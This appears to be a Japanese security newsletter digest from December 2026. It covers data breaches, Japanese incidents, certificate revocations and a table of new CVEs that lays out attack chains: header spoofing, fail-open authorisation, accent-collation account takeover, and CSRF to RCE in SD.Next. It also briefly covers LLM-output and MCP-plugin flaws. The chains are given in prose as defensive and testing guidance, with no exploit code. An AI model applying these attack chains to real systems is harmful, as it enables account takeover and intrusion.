- **なぜ重要か**: **LLM の出力は「信頼できない入力」として扱う** という原則の典型的な違反である。コード診断では、LLM の応答をパース (JSON・ツール引数) した値が、どの sink (パス、SQL、シェル、テンプレート) に流れるかを追う項目を足したい。
- 出典: [OSV GHSA-5j8x-q7q6-58j5](https://osv.dev/vulnerability/GHSA-5j8x-q7q6-58j5)

### [2026-12-13] WordPress のプラグイン「Secure MCP Server for Claude, ChatGPT, Gemini and other AI Agents」(miniOrange) に CSRF (CVE-2026-148796)
- **何が起きたか**: Patchstack によると、miniOrange の WordPress 用 MCP サーバーのプラグインは、1.5.13 未満に CSRF の欠陥があった (CVSS 8.8)。管理者に細工したページを開かせると、管理者の権限で操作を実行させられる。詳しい対象の操作は公開されていない。
- **なぜ重要か**: WordPress をエージェントから操作させる MCP のプラグインは、「エージェントに管理者の権限を渡す」設定画面を持つ。ここが CSRF で書き換えられると、攻撃者のエージェントやトークンを登録される可能性がある (評価)。WordPress の診断では、MCP 系のプラグインの有無も確認したい。
- 出典: [Patchstack](https://patchstack.com/database/wordpress/plugin/miniorange-secure-mcp-server/vulnerability/wordpress-secure-mcp-server-for-claude-chatgpt-gemini-and-other-ai-agents-plugin-1-5-13-cross-site-request-forgery-csrf-vulnerability)

### [2026-12-13] [続報] SANS ISC、ARTEX を狙うハニーポット「ArtexPot」の利点とリスクを整理
- **前回から変わったこと**: 12/8 号で、NebuSec が ARTEX の弱点を突くハニーポット ArtexPot を公開したことを伝えた。SANS ISC の日誌 (12/13) は、ArtexPot を「独立に検証された製品でも、確実に無力化できるものでもない」とした。そのうえで、情報収集の価値はあるが、**囮そのものが攻撃面になる** と整理した。検知については、IP やシグネチャではなく、WAF・API の要求、ID のイベント、クラウドの操作、DNS・外向きの通信、プロセスの親子関係を時系列でつなぐことを勧めている。
- **なぜ重要か**: 12/13 号の「NemesIIS の攻撃で ARTEX が侵入から 21 分間 machineKey を探した」記録と合わせると、AI 攻撃の検知は「1 つの手口」ではなく「操作の連なり」で見る必要がある。
- 出典: [SANS ISC Diary 33618 (2026-12-13)](https://isc.sans.edu/diary/rss/33618)

## セキュリティニュース

### [2026-12-12] MediaTek の mt_wifi の欠陥の一括公開 (詳細は「今日の深掘り」)
- **何が起きたか**: WPA3 / WPA2 の認証回避、SAE の鍵の受動的な復元など 8 系統と、追加の 47 件。GL.iNet の最新の安定版でも未修正である。
- **悪用・PoC**: PoC は公開済み。悪用の観測は報告されていない。
- 出典: [oss-security](https://seclists.org/oss-sec/2026/q4/1132)

### [2026-12-12] [続報] 決済代行 APEXX の侵害、Ryanair に加えて Jet2 (約 7 万 5,000 人) と Wizz Air も公表。Gumtree・Premier Inn にも影響
- **前回から変わったこと**: 12/13 号では Ryanair (約 50 万人) を伝えた。Financial Times によると、Jet2 も同じ APEXX の侵害で約 7 万 5,000 人の顧客が影響を受け、うち 23 人は決済の情報まで見られた。Wizz Air は 12/10 に、wizzair.com のアカウントのメールアドレスとパスワードのハッシュへのアクセスを確認したと公表し、利用者にパスワードの変更を求めた (APEXX との関係は記事では明示されていない)。BBC によると、同じ金曜に Gumtree と Premier Inn も APEXX に関連するインシデントを公表した。
- **なぜ重要か**: 決済代行のような「多くの事業者の裏にある 1 社」が破られると、別々の会社の公表が数日で続く。自社の委託先の中で、顧客の情報を集中して持つ事業者を洗い出しておきたい。
- 出典: [Security Affairs (2026-12-12)](https://securityaffairs.com/205338/data-breach/ryanair-wasnt-alone-wizz-air-and-jet2-confirm-data-breaches.html)

### [2026-12-12] Deloitte、米国の従業員の給与データへの不正アクセスを確認。顧客や顧客のシステムには影響なしと説明
- **何が起きたか**: Deloitte は 12/11、許可のない第三者が、米国の従業員の給与記録に関わる社内データにアクセスしたと認めた。Bloomberg が見た社内メールによると、攻撃は 2026-09-21 に起きた。影響を受けた人数と、漏れた情報の種類は明らかにしていない。
- **なぜ重要か**: 発生から公表まで約 3 か月かかった。監査・コンサルの大手は多くの企業の内部情報に触れるので、侵害の経路が明らかになるかを追いたい。
- 出典: [Cyber Security News (2026-12-12)](https://cybersecuritynews.com/deloitte-confirms-data-breach/)

### [2026-12-12] 法執行: ニュージーランドの医療ポータル ManageMyHealth を攻撃した「KAZU」ランサムウェアの容疑者を、モロッコで逮捕
- **何が起きたか**: モロッコの当局は、KAZU を運営した疑いでモロッコ国籍の人物を逮捕した。KAZU は 2025 年 12 月、盗んだ患者のログイン情報で ManageMyHealth に入り、9 万 9,416 人分の健康記録を持ち出した。ニュージーランドのプライバシー・コミッショナーは、アクセス制御の弱さで、入ったアカウント以外の患者の記録も見えたと指摘していた。KAZU は約 11 万 1,000 NZ ドルを要求していた。捜査には、ニュージーランド警察・NCSC・米国の機関・モロッコの王立憲兵隊が加わった。
- **なぜ重要か**: 原因は「盗んだ資格情報 + 他の患者の記録が見えるアクセス制御の不備 (IDOR)」で、診断でよく見る組み合わせである。患者・会員向けのポータルでは、ログイン後の ID の差し替えを必ず試したい。
- 出典: [Hackread (2026-12-12)](https://hackread.com/kazu-ransomware-arrest-morocco-managemyhealth-breach/)

### [2026-12-13] 中国系の StormBamboo、ネパール・チベットの洪水を口実にしたメールで 200 以上の標的に Sliver を配布 (Volexity)
- **何が起きたか**: Volexity によると、StormBamboo (Evasive Panda / Daggerfly と重なる) は、2026-08-26 のネパール・チベットの洪水の 1 週間後、チベットの組織などに「死傷者と行方不明者の確認を手伝ってほしい」というメールを 200 以上の宛先に送った。送信元にはネパールのバグマティ州政府の侵害したアカウントを使った。添付の代わりに、侵害したインドの正規サイト (医科大学、警察など) に置いたファイルへのリンクを使い、Sliver のインプラントを入れた。
- **なぜ重要か**: 正規の政府のアカウントと正規のサイトを使うので、送信元や URL の評判では止められない。OSS の C2 の Sliver が国家系にも使われ続けていて、検知ルールは Sliver の既定の設定 (ポート、証明書、名前付きパイプ) を前提にしすぎないほうがよい。悪用: 実際の攻撃。
- 出典: [The Hacker News (2026-12-13)](https://thehackernews.com/2026/12/china-linked-hackers-use-nepal-tibet.html)

### [2026-12-12] Emacs、既定の設定で VHDL のプロジェクトファイルの Lisp を無条件に実行。22.1 以降の全バージョンが対象 (CVE-2026-149590)
- **何が起きたか**: Emacs のメンテナーの Sean Whitton 氏は oss-security で、X3r0Day 氏の報告を公開した。Emacs は既定で、VHDL のプロジェクトファイルに書かれた Lisp を実行する。攻撃者はこのファイルを、VHDL と無関係な tarball や Git のリポジトリに紛れ込ませられる。22.1 以降のすべてのバージョンが対象で、修正は 31.2 に入る。パッチは投稿に添付されている。
- **なぜ重要か**: 「信頼できないリポジトリをエディターで開くだけでコードが動く」類型で、VS Code の Workspace Trust と同じ問題である。CTF の問題や、検体・顧客のリポジトリを Emacs で開く人は、31.2 を待たずにパッチを当てたい。PoC: 投稿の説明で再現は容易。
- 出典: [oss-security (2026-12-12)](https://seclists.org/oss-sec/2026/q4/1133)

### [2026-12-12] CPython の `http.client`、Content-Length が複数あるレスポンスで 1 つを任意に採用。プロキシ経由でレスポンス分割の恐れ (CVE-2026-147483)
- **何が起きたか**: Python Software Foundation は 12/11 (米国時間) に、Medium の脆弱性として公表した。`http.client` は、サーバーの応答に値の違う Content-Length が複数あると、どちらかを任意に選んでいた。クライアントがプロキシの背後にある場合などに、レスポンス分割 (response splitting) につながる。
- **なぜ重要か**: RFC 9110 / 9112 では、値の違う Content-Length は拒否すべきとされている。同じ判断の抜けは、ほかの言語の HTTP クライアントにもありうる。HTTP Desync の診断では、サーバー側だけでなく、**内部で HTTP を話すクライアント (SSRF の先、Webhook の送信側)** にも同じ試験をする価値がある。
- 出典: [oss-security (Python security-announce の転送)](https://seclists.org/oss-sec/2026/q4/1123) / [cpython PR #163346](https://github.com/python/cpython/pull/163346)

### [2026-12-12] Apache StreamPipes 0.99.0: OAuth ログインの Cookie で信頼できないデータの Java デシリアライズ (CVE-2026-105940) など 2 件
- **何が起きたか**: Apache は、StreamPipes 0.97.0〜0.99.0 未満で、OAuth ログインを有効にしていると、未認証の攻撃者が細工した Cookie で Java のデシリアライズを起こせると公表した (重要度 important)。影響は DoS と SSRF としている。同時に、データエクスプローラーの列名とフィルターの識別子が無害化されていない欠陥 (CVE-2026-104987) も公表した。
- **なぜ重要か**: 「Cookie をデシリアライズする」実装は、ガジェットチェーン次第で RCE に化ける。公表の時点の影響は DoS と SSRF だが、クラスパスに何があるかで評価が変わる (評価)。
- 出典: [oss-security (CVE-2026-105940)](https://seclists.org/oss-sec/2026/q4/1122) / [oss-security (CVE-2026-104987)](https://seclists.org/oss-sec/2026/q4/1121)

### [2026-12-12] Apache Velocity 2.5: SecureUberspector の禁止リストに漏れ。テンプレートから JVM のシステムプロパティを読めた (CVE-2026-136121)
- **何が起きたか**: Velocity Engine 1.5〜2.4.1 では、SecureUberspector を有効にしていても、`Integer.getInteger()`・`Long.getLong()`・`Boolean.getBoolean()` を通じて、テンプレートの作者が JVM のシステムプロパティを読めた。数値や真偽値として解釈できる値だけが漏れ、コード実行にはならない (重要度 low)。発見者として「MopMonk-AI」という名前も記載されている。
- **なぜ重要か**: SSTI の対策で「禁止リスト」を使うと、同じ機能を持つ別のメソッドから迂回される。Velocity・FreeMarker・Thymeleaf のサンドボックスの診断で、ラッパー型の static メソッドを試す項目にできる。
- 出典: [oss-security (2026-12-12)](https://seclists.org/oss-sec/2026/q4/1130)

### [2026-12-12] Xen、x86 の HVM / PV のゲストからハイパーバイザーを落とせる欠陥 3 件 (XSA-549〜551)
- **何が起きたか**: Xen Project は、HVM のゲストのエミュレートした MMIO アクセスでの停止 (XSA-549 / CVE-2026-142566)、compat の `XENMEM_increase_reservation` での BUG() (XSA-550 / CVE-2026-142567)、PV のエミュレーション中の NULL の cpu_policy の参照 (XSA-551 / CVE-2026-142568) を公表した。
- **なぜ重要か**: どれもゲストからホスト全体を止める DoS で、マルチテナントの Xen 基盤 (一部のクラウド、Qubes OS など) では影響が大きい。
- 出典: [oss-security XSA-549](https://seclists.org/oss-sec/2026/q4/1125) / [XSA-550](https://seclists.org/oss-sec/2026/q4/1126) / [XSA-551](https://seclists.org/oss-sec/2026/q4/1127)

### [2026-12-12] Cloudflare、管理する証明書 1 億枚超を 2027-01-15 までに P-384 に切り替え。P-256 の CA の不信任の期限より前に
- **何が起きたか**: Cloudflare は、P-256 の CA 鍵を含む証明書チェーンをブラウザーと Windows が信頼しなくなる期限 (Windows は 2027-02-23、Chrome・Apple・Edge は 2027-03-15) に向けた計画を出した。訪問者との接続で使う管理証明書 1 億枚超を、2027-01-15 までに P-384 のチェーンと鍵で発行し直す。自分で証明書をアップロードしている顧客は、P-256 のチェーンを自分で発行し直す必要がある。オリジンとの接続では、すでに 30% 超が耐量子の鍵交換を使っていて、2027 年 1 月から Origin CA が ML-DSA の私的な証明書を出す。
- **なぜ重要か**: 背景として、12/8 号で扱った P-256 の不信任と、NSA による AI の暗号研究の一時停止の要請がある (背景引用)。自社の証明書・JWT (ES256)・SSH の鍵で P-256 を使っている箇所の棚卸しを、年内に済ませておきたい。
- 出典: [Cloudflare Blog (2026-12-11 UTC)](https://blog.cloudflare.com/pq-your-domain/)

### [2026-12-13] Microsoft 365 のデスクトップアプリで、サインアウトと再ログインのループの障害 (OP1589375)。12/12 に解消
- **何が起きたか**: 12/12、Word や Excel などのデスクトップアプリで、利用者がサインアウトされ、再ログインのページを読み込めない障害が起きた。Microsoft は OP1589375 として追跡し、回復を確認したとしている。原因と影響の範囲は公表していない。
- **なぜ重要か**: 12/13 号の「12 月の更新の後、Intune 管理の一部の Windows 11 で Windows Hello が使えない」件とは別の障害である。障害時に「再ログインを求める偽のページ」を使うフィッシングが増えやすいので、利用者への案内を出す価値がある (評価)。
- 出典: [Cyber Security News (2026-12-13)](https://cybersecuritynews.com/microsoft-365-outage-sign-in-loops/)

### [2026-12-12] [続報] 米国の失業保険システムへの攻撃、米労働省の監察官室が州と連携して対応と表明
- **前回から変わったこと**: 12/11 号では「17 州、7 州がポータルを停止」を伝えた。米労働省の監察官室は、州の労働力の機関へのサイバーインシデントを把握し、連邦と州で協力して対応していると The Record に述べた。12/11 の時点で、コネチカット・ペンシルベニア・テネシーはサイトに障害の告知を出し、ルイジアナとメリーランドは停止中だった。ユタは支払いの遅れを告知した。
- **なぜ重要か**: 年末の給付の時期に重なり、停止が長引いている。本人確認と口座の変更の流れを狙う攻撃なので、復旧の後も同じ手口が続くかに注意したい。
- 出典: [The Record (2026-12-11 19:00 UTC)](https://therecord.media/dept-of-labor-coordinating-with-states-unemployment-incident)

## 新規 CVE / Advisory (バリアントハント起点候補)

> 採用基準: 公開日 2026-12-12 以降 / 修正コミット公開済み or バグクラスが言語化可能なものを優先
> 確認: CISA KEV の JSON (cisa.gov と GitHub のミラー) は 2026-12-11T20:18Z の版から更新されておらず、12/12 以降の追加はない。EPSS (2026-12-13 付) は下の表のどれも 0.01 未満。

| CVE / GHSA | 製品 (脆弱バージョン) | CWE / CVSS | バグクラス概要 (条件+sink+結果) | 修正コミット | 優先シグナル |
|-----------|---------------------|-----------|---------------------------------|------------|------------|
| CVE-2026-150683 / GHSA-9m5m-cr24-m367 | Incus 7.7.0 未満 | CWE-290 / 9.4 (v4) | クラスターのメンバー間で転送された要求の `X-Incus-forwarded-*` ヘッダーを、制限つきの TLS 証明書の利用者からの要求でも信頼する → 「ローカルの管理者」を名乗るヘッダーで権限確認を通る → クラスター全体を無制限に操作 | [diff](https://github.com/lxc/incus/commit/13f60bb2c9dd558529734aa88b18b0ca56dc4d6a) | Critical / 内部ヘッダーの信頼 |
| CVE-2026-150684 (同 GHSA) | Incus 7.7.0 未満 (`core.trust_ca_certificates` 有効時) | CWE-863 / 9.4 (v4) | CA が発行した制限つきクライアントが、自分の信頼エントリの削除・鍵の変更、署名の再エンコード、metrics 用の証明書、起動中の `/internal/sql` などで制限の判定から外れる → サーバーを無制限に操作 | [diff](https://github.com/lxc/incus/commit/6517962438c1bd3c0e287b9e4e28b9373908b89f) (ほか 3 件) | Critical |
| CVE-2026-150682 (同 GHSA) | Incus 7.3.0〜7.7.0 未満 | CWE-863 / 9.0 (v4) | `Router.isRestrictedTLS` が、証明書のキャッシュにない指紋を「制限なし」と判定 (fail-open) → 別の要求の処理中に trust API で証明書を更新すると、キャッシュから外れた瞬間に全権限 → ホストの root | [diff](https://github.com/lxc/incus/commit/f17b193de4ad55a2b851935109527df928b7b7df) | 競合状態 + fail-open |
| CVE-2026-130877 | external-secrets-operator (Red Hat の配布を含む) | CWE-200 / 9.9 | 秘密のリソースを管理できる利用者が、プロバイダーの設定で送信先を指定 → コントローラーが自分のサービスアカウントのトークンを攻撃者のサーバーに送る → そのトークンでクラスターの管理者権限 | [advisory](https://access.redhat.com/security/cve/CVE-2026-130877) (commit 不明) | Critical / K8s の権限昇格 |
| CVE-2026-150674 / GHSA-2f9c-7xj7-gh55 | better-auth 1.3.7〜1.7.16 未満、1.8.0-beta.0〜beta.5 未満 (emailOTP) | CWE-289 / 9.1 (v4) | アクセントを区別しない照合順序の DB で、アクセント違いのメールアドレス (`é` と `e`) が同じ利用者に一致 → 攻撃者のアドレスにパスワードリセットの OTP が届く → 他人のアカウントを乗っ取り | [diff](https://github.com/better-auth/better-auth/commit/f25081ac0476a9a4295f7a9736ae7239974c7b1e) | 未認証の乗っ取り / 水平展開しやすい |
| CVE-2026-150675 / GHSA-9p5w-h4pr-fcrc | `@better-auth/electron` 1.5.0-beta.12〜1.7.16 未満 | CWE-288 / 9.1 (v4) | デスクトップのサインインで、2 要素目の前に発行した認可コードを electron のトークンエンドポイントで交換できる → パスワードだけで完全なセッション (2FA の回避) | [diff](https://github.com/better-auth/better-auth/commit/f25081ac0476a9a4295f7a9736ae7239974c7b1e) | 2FA の回避 |
| CVE-2026-144982 / GHSA-7hwx-r6jm-pwgw | Elixir の HTTP クライアント `mint` | CWE-297 / 9.1 (v4) | 既定の `partial_chain` が、トラストストアの公開鍵に一致すれば、サーバーのエンドエンティティ証明書そのものを信頼のアンカーにする → OTP が空のパスを検証し、ホスト名を確認しない → 1 台のサーバーを pin しただけのクライアントが、任意のホスト名でそのサーバー (と、その鍵で署名した偽証明書) を受け入れる | [diff](https://github.com/elixir-mint/mint/commit/1cb46db287279277c5e0fd1a66f1af6f759aca2e) | 証明書の pin の誤実装 |
| CVE-2026-150644 / GHSA-f69f-xmgp-jr7p | Hanko (認証サーバー) backend 3.2.2 未満 | CWE-1394 / 8.6 (v4) | `secret_keys` を設定しないと既定の鍵を使う → 第三者 OAuth の state を `redirect_to` と `code_verifier` 込みで偽造 → 被害者の `hanko_token` を攻撃者のサイトに送らせてセッションを取る | [diff](https://github.com/teamhanko/hanko/commit/60dc476a842602bec926685bfbeb780b7eb4ef6a) | 既定の鍵 / 未認証の乗っ取り |
| CVE-2026-121654 | Complianz (WordPress の Cookie 同意プラグイン) 7.5.8 以下 | CWE-73 / 8.1 | 未認証のコメントの著者名に `\|` で囲んだ URL を入れる → Cookie ブロッカーの正規表現が画像として拾い、Google Maps の目印があればサーバー側で取得・`image/webp` に変換 → ImageMagick 6 の SVG の `text:/path` で任意のローカルファイルの中身を Web から見える画像に描く | [changeset](https://plugins.trac.wordpress.org/changeset/3827557/complianz-gdpr/trunk/functions.php) | 未認証のファイル読み取り / 導入数が多い |
| CVE-2026-151063 / GHSA-4jm9-cxc8-rx8r | SD.Next (画像生成の Web UI) 2026-12-01 まで | CWE-352 / 8.7 (v4) | 認証のない API に Origin の確認がない → 悪性のページからクロスサイトの multipart POST で `/sdapi/v1/upload` に `.py` を書き、`/sdapi/v1/restart` で実行 → 利用者の PC で RCE | [diff](https://github.com/vladmandic/sdnext/commit/6fbc136312036455e8862544fcd119a33777ce03) | ローカルの AI ツールの RCE |
| CVE-2026-150705 / GHSA-3q39-wmcx-q397 | goshs (Go の簡易ファイルサーバー) 2.1.1〜2.1.9 | CWE-636 / 8.7 (v4) | `.goshs` の ACL ファイルを読めない・壊れているとき、一括ダウンロード (`?bulk`) の処理が fail-open → 未認証で保護したディレクトリを ZIP で取得 | [diff](https://github.com/goshs-labs/goshs/commit/2dc4a1124a168fe83624f42c28e4c68a7dd42204) | ペンテストで使う道具 |
| CVE-2026-150652 / CVE-2026-150653 / GHSA-j8pm-gj4c-rq4x | `league/commonmark` 2.9.1 未満 | CWE-1333, CWE-407 / 8.7 (v4) | フェンスの開始の正規表現の二次のバックトラック、またはデリミタの処理のキャッシュキーに生の長さを入れて無制限化 → 1 リクエストで約 27 秒の CPU を消費する未認証の DoS | [diff](https://github.com/thephpleague/commonmark/commit/d9375fadc308a63a02950a68d822417a6e4c33b2) / [diff](https://github.com/thephpleague/commonmark/commit/e0036ef031fd36ec1c3c82db8743fc928b5271c8) | PHP の Markdown で広く使われる |
| CVE-2026-151064 | Question2Answer 1.8.8 まで | CWE-640 / 9.1 (v4) | メール配信の解除リンクに入れた `emailcode` が使用後も消されず、パスワードリセットのコードとしても通る → 転送・傍受された解除リンクから他人のパスワードを変更 | [issue](https://github.com/q2a/question2answer/issues/1019) (commit 不明) | トークンの用途の混同 |
| CVE-2026-150712 | GNU a2ps 4.15.8 まで | CWE-78 / 8.5 (v4) | 委譲 (delegation) の `$f`・`$N` のメタシーケンスが、エスケープせずに `popen()` のコマンドに展開 → `'`・`$()`・バッククォートを含むファイル名でコマンド実行 | [bug-a2ps ML](https://lists.gnu.org/archive/html/bug-a2ps/2026-11/msg00000.html) (commit 不明) | 印刷・変換のパイプライン |
| CVE-2026-147483 | CPython `http.client` | (Medium) | 値の違う複数の Content-Length のうち 1 つを任意に採用 → プロキシ経由のレスポンス分割 | [PR #163346](https://github.com/python/cpython/pull/163346) | HTTP Desync のクライアント側 |

**今日の CVE 所感**:
- 一番まとまっているのは、**「判定できないときに許可する」(fail-open)** である。Incus の `isRestrictedTLS` (キャッシュにない指紋は制限なし)、goshs (ACL を読めないと一括ダウンロードを通す) がそれにあたる。Incus は加えて、`X-Incus-forwarded-*` という**内部向けのヘッダーを外部の利用者の要求でも信じていた**。12/13 号の Envoy の内部ヘッダー (PortSwigger) と同じ構造である。クラスターや前段のプロキシが付ける `X-*-Forwarded-*` 系のヘッダーを、外から付けて送る試験は、LXD・Proxmox・Kubernetes のアグリゲーション API などにも横展開できる。
- 認証系では、**「同じ人」の判定がずれる** バグが 2 件ある。better-auth は DB の照合順序 (アクセントを区別しない) とアプリの比較が食い違った。Question2Answer は、配信の解除用のコードとリセットのコードが同じ値だった。照合順序の問題は、MySQL の `utf8mb4_general_ci` や SQL Server の `_AI` 照合を使う、ほかの認証ライブラリ (NextAuth / Auth.js、Devise など) でも成立しうるので、`é` や全角の文字を混ぜたアドレスでリセットを試す価値がある。
- 証明書の検証では、mint の `partial_chain` の既定が、**エンドエンティティ証明書を信頼のアンカーにするとホスト名の確認も消える** という分かりにくいバグだった。Erlang/OTP の `ssl` を使う他のクライアント (hackney、gun など) で、同じような `partial_chain` を独自に書いていないかを確認したい。
- 診断で先に見るのは、WordPress の Complianz (導入数が多く、未認証) と、better-auth を使う Next.js 系のアプリである。

## 日本国内のセキュリティ動向

### 国内インシデント・事故

### [2026-12-13] ウォンテッドリー、不正アクセスを確認し「Wantedly」「Wantedly People」など全サービスを停止。再開は未定
- **何が起きたか**: ウォンテッドリーは 12/13 午前 10 時 32 分ごろに第三者による不正アクセスを確認し、被害の拡大を防ぐため午後 2 時 8 分に全サービスを止めた。午後 6 時 5 分の第 1 報では、情報漏えいの有無と原因は明らかにしていない。止まっているのは、ビジネス SNS「Wantedly」、名刺管理の「Wantedly People」、採用管理の「Wantedly Hire」、転職支援の「Mendy」、「Engagement Suite」(Perk・Pulse・Story) である。個人情報保護委員会などへ報告するとしている。12/10 の同社の発表では、Wantedly の個人の利用者は 450 万人、登録企業は 4 万 5,000 社を超える。
- **なぜ重要か**: Wantedly People は、利用者が撮った名刺の情報 (取引先の氏名・役職・連絡先) を持つ。自分が使っていなくても、自分の名刺が他人に登録されている可能性がある。漏えいが確認されれば、取引先を装ったフィッシングの材料になる (評価)。
- 出典: [CNET Japan (2026-12-13)](https://japan.cnet.com/article/35256282/)

### [2026-12-12〜13] ANA、「ANA マイレージクラブ」のシステムで不正アクセスの試みを検知し、会員向けサービスを停止。会員は約 4,700 万人
- **何が起きたか**: ANA の広報によると、12/12 午前に AMC のシステムで不正アクセスの試みを検知し、予防的措置として会員向けのサービス (マイページを含む) を止めた。13 日午後 2 時の時点でも利用できず、漏えいの有無とマイル残高への影響は「確認中」(13 日午後 1 時 30 分時点) としている。旅客系の基幹システム (PSS) には影響はなく、運航にも影響はない。ANA は、ログアウトした状態で予約やチェックインをするよう案内している。特典航空券・アップグレード、ANA SKY コインでの支払い、マイルの積算は止まり、ANA Pay や ANA トラベラーズなど AMC の会員認証を使う関連サービスにも影響が出ている。ANA HD の IR 資料によると、AMC の会員数は 2026 年 3 月末で約 4,700 万人。
- **なぜ重要か**: 12/9 の Amadeus の障害 (12/10・12/13 号) とは別の事象である。会員 ID・パスワードの使い回しを狙うリスト型攻撃の可能性も、侵入の可能性もある (原因は未公表)。マイルはポイント交換で現金化できるので、乗っ取りの動機が強い。ANA は 9 月にも、メールアカウントの乗っ取りを経由した不正ログインについて注意喚起していた (背景)。
- 出典: [日経クロステック (2026-12-13)](https://xtech.nikkei.com/atcl/nxt/news/24/03507/) / [ANA のお知らせ](https://www.ana.co.jp/ja/jp/special-notice/001661.html)

### [2026-12-12] 韓国の美容医療アプリ「カンナムオンニ」、日本の利用者約 42 万人分の個人情報の流出を新たに確認と発表 (NHK)
- **何が起きたか**: NHK によると、運営会社は、日本の利用者約 42 万人分の個人情報の流出が新たに確認されたと発表した。同アプリは 9 月に、API への不正アクセスで、日本の約 4 万 8,000 人を含む約 22 万人分 (氏名・電話番号・メールアドレス・予約時の写真など) の漏えいを公表していた (背景)。
- **なぜ重要か**: 日本の利用者の被害の規模が、9 月の公表の約 9 倍になった。施術の相談の写真や病院名は、名前を出して脅す詐欺に使われやすい。原因が API への不正アクセスなので、モバイルアプリの API の認可の診断 (BOLA) の重要さを示す事例でもある。
- 出典: [NHK (2026-12-12 07:52)](https://news.web.nhk/newsweb/na/nd-20261212de90512)

### [2026-12-12] GMO グローバルサイン・HD の「WADAX」の WordPress 向けサーバーに不正アクセス。利用者のメール本文・DB・設定ファイルが漏えい
- **何が起きたか**: GMO グローバルサイン・ホールディングスは 12/10、レンタルサーバー「WADAX by GMO」の「あんしん WP サーバー」が不正アクセスを受けたと発表した (CNET Japan は 12/12 に報道)。12/3 に一部の利用者のサイトに不正なプログラムを置かれ、**同社のサーバー管理の不備から管理者権限を奪われた**。不正アクセスを確認したサーバーは 4 台、契約は 712 件 (12/9 時点)。1 台で、サイトの内容、メールアドレス、メール本文、DB の接続情報を含む `wp-config.php`、バックアップなどの漏えいを確認した。残る 3 台のデータや、メール・ファイル転送のパスワードも漏れた可能性がある。クレジットカード会社をかたる不審なメールも一部で確認された。
- **なぜ重要か**: 共用サーバーで、1 つのサイトへの侵入から**サーバー全体の管理者権限**まで広がった。共用ホスティングの診断では、利用者間の分離 (ファイルの権限、PHP の実行ユーザー、open_basedir) を確認する価値がある。対象の利用者は、WordPress・メール・DB のパスワードをすべて変える必要がある。
- 出典: [CNET Japan (2026-12-12)](https://japan.cnet.com/article/35256247/)

### [2026-12-13] ソースネクスト、会員情報 2,251 万 9,986 件の漏えいの最終報告。「内部専用」の API に認証がなく、保守作業でパスワードを復号して返すようになっていた
- **何が起きたか**: ソースネクストは 12/11、10 月の不正アクセスの最終報告を出した (CNET Japan は 12/13 に報道)。流出は 2,251 万 9,986 件 (ソースネクスト ID の数) で、10/15 の公表から 26 件増えた。取得されていた期間は 10/9 午前 4 時 27 分ごろから 10/11 午前 1 時 39 分ごろまで。原因は、社内専用の会員情報取得 API が、2023 年 7 月の稼働の前に、委託先の設定漏れで外部から接続できる状態になっていたこと。「内部専用」として認証も付けていなかった。パスワードは暗号化して保存していたが、保守作業でプログラムが変更され、**復号した状態で返すようになっていた**。この変更は影響の確認や同社の承認を経ずに行われ、同社も把握していなかった。2027 年 1 月末ごろに一方向ハッシュに切り替える。
- **なぜ重要か**: 「内部専用だから認証なし」「暗号化 (可逆) で保存」「承認のない変更」の 3 つが重なった。診断では、社内向けの API を外から列挙する試験 (サブドメイン、`/internal/`、`/api/v1/admin` など) と、パスワードが応答に含まれないかの確認を、本番で必ずしたい。
- 出典: [CNET Japan (2026-12-13)](https://japan.cnet.com/article/35256269/) / [ソースネクスト (最終報)](https://www.sourcenext.com/support/i/2026/1211_info/)

### [2026-12-12] [続報] 国税庁、「不審な通信」で止めていた 6 サイトを 12/12 19 時ごろ再開。電子入札システムは停止が続く
- **前回から変わったこと**: 12/12 号では、公売の参加者のメールアドレスなど約 230 件の漏えいを伝えた。国税庁は 12/12 19 時ごろ、12/9 23 時ごろから止めていた国税庁・e-Tax・路線価・公売・審判所・税大の 6 サイトを、緊急点検で安全を確認したとして再開した。公売サイトから使う電子入札システムは、再開の時点でも止まっている。
- **なぜ重要か**: 漏えいが確認された公売の関連のシステムだけがまだ止まっていて、原因の箇所に近いとみられる (評価)。年末調整の時期で影響が大きかった。
- 出典: [ITmedia Mobile (2026-12-13)](https://www.itmedia.co.jp/mobile/articles/2612/13/news009.html)

### 国内の注意喚起・ガイドライン・政策

### [2026-12-13] [続報] JPRS、セコムのシリアル番号の欠陥を受け、2026-11-05 23:00 より前に発行したすべての有効なサーバー証明書を失効へ。12/19 0:00 までに入れ替えを
- **前回から変わったこと**: 12/13 号では、セコムトラストシステムズが TLS 証明書 14 万 1,218 枚と S/MIME 証明書 1,961 枚を 12/19 までに失効させると Mozilla に報告したことを伝えた。JPRS は 12/13、自社のサーバー証明書発行サービス (従来版・ACME 対応版) の発行局のシステムをセコムが運用していて、**2026-11-05 23:00 (JST) より前に発行した有効な証明書はすべて失効の対象**になると案内した。2026-12-19 (土) 0:00 までに再発行と入れ替えが必要である。ACME 対応版では ARI (ACME Renewal Information) を設定していて、ARI に対応したクライアントなら自動で更新される。Mozilla の Bugzilla 2096366 では、対象の発行局として JPRS の OV / DV の G4 と 2024 G1 系が挙げられている。
- **なぜ重要か**: JPRS の証明書は、.jp のドメインと一緒に使っている国内の企業・自治体が多い。週末をはさんで期限まで 5 日しかない。ARI に対応していない ACME クライアント (古い certbot など) は自動で更新されないので、手で更新を強制する必要がある。
- 出典: [JPRS (2026-12-13)](https://jprs.jp/pubcert/info/notice/20261213-certificate-reissue.html) / [INTERNET Watch (2026-12-14)](https://internet.watch.impress.co.jp/docs/news/2164370.html) / [Bugzilla 2096366](https://bugzilla.mozilla.org/show_bug.cgi?id=2096366)

### [2026-12-12] [続報] NII、大学・研究機関向けの UPKI 電子証明書も失効の対象と案内。入れ替えが難しい機関は 12/15 正午までに申し出を
- **前回から変わったこと**: 国立情報学研究所 (NII) は 12/12、UPKI 電子証明書発行サービスの発行元の CA (NII Open Domain CA - G7 RSA / G7 ECC / G8 RSA / G8 ECC、SECOM Passport for PublicID SMIME RSA CA 2023 / 2024) を運用するセコムで、シリアル番号を第三者が予測できる方法で生成していたと案内した。対象の証明書を持つ機関に、直ちに再発行と入れ替えを始めるよう求めている。確認の方法として、`openssl s_client` と `openssl x509 -noout -issuer -startdate` で、発行者が「NII Open Domain CA - G7 / G8」で開始日時が「Nov 5 10:57:00 2026 GMT」より前なら対象と示した。大学病院や入試のシステムなど期限内の入れ替えが難しい機関は、**12/15 (火) 12:00 まで**に NII に連絡するよう求めている。S/MIME の証明書は、過去の暗号化メールを読むために、旧証明書と秘密鍵を消さないよう注意している。
